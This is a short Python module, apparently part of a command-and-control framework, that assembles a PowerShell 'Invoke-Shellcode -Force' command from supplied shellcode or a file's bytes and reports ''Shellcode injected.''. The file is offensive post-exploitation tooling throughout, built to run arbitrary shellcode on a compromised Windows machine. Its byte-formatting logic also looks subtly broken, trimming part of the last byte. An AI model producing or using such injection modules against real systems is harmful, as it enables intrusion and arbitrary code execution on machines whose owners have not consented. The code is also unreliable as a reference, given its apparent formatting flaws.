import base64

from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        params = context.params
        script_end = "\nInvoke-Shellcode -Force"

        for option, values in params.items():
            if (
                option.lower() != "agent"
                and option.lower() != "listener"
                and values
                and values != ""
            ):
                if option.lower() == "shellcode":
                    # transform the shellcode to the correct format
                    sc = ",0".join(values.split("\\"))[0:]
                    script_end += " -" + str(option) + " @(" + sc + ")"
                elif option.lower() == "file":
                    data = base64.b64decode(params["File"].get_base64_file())
                    sc = ",".join([f"0x{byte:02x}" for byte in data])
                    script_end += f" -shellcode @({sc[:-1]})"
                else:
                    script_end += " -" + str(option) + " " + str(values)

        script_end += "; 'Shellcode injected.'"

        return context.finish(script_end)
